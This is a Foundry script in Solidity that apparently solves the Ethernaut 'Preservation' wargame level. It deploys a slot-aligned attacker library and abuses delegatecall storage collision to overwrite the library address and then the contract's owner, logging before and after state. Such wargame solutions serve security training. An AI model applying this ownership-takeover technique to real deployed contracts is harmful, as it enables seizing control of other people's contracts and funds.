// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";
import {IPreservation} from "../src/interfaces/IPreservation.sol";
import {PreservationAttack} from "../src/attackers/PreservationAttack.sol";

contract PreservationScript is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address instance = vm.envAddress("INSTANCE_ADDRESS");
        address player = vm.addr(privateKey);

        IPreservation target = IPreservation(instance);

        address ownerBefore = target.owner();
        address lib1Before = target.timeZone1Library();

        console2.log("--- Preservation Exploit ---");
        console2.log("Target Instance         :", instance);
        console2.log("Player Address          :", player);
        console2.log("timeZone1Library Before :", lib1Before);
        console2.log("Owner Before            :", ownerBefore);

        if (ownerBefore == player) {
            console2.log("Player is already the owner! Submit instance in Ethernaut.");
            return;
        }

        vm.startBroadcast(privateKey);

        // 1. Deploy our slot-aligned malicious library contract
        PreservationAttack attackerContract = new PreservationAttack();
        console2.log("Deployed PreservationAttack at:", address(attackerContract));

        // 2. Step 1: Overwrite Slot 0 (timeZone1Library) with PreservationAttack's address
        target.setFirstTime(uint256(uint160(address(attackerContract))));

        // 3. Step 2: Delegatecall into PreservationAttack.setTime to overwrite Slot 2 (owner)
        target.setFirstTime(uint256(uint160(player)));

        vm.stopBroadcast();

        address ownerAfter = target.owner();
        console2.log("timeZone1Library After  :", target.timeZone1Library());
        console2.log("Owner After             :", ownerAfter);

        require(ownerAfter == player, "Exploit failed: owner not transferred to player");
        console2.log(">>> SUCCESS! Preservation ownership claimed! Submit instance in Ethernaut. <<<");
    }
}
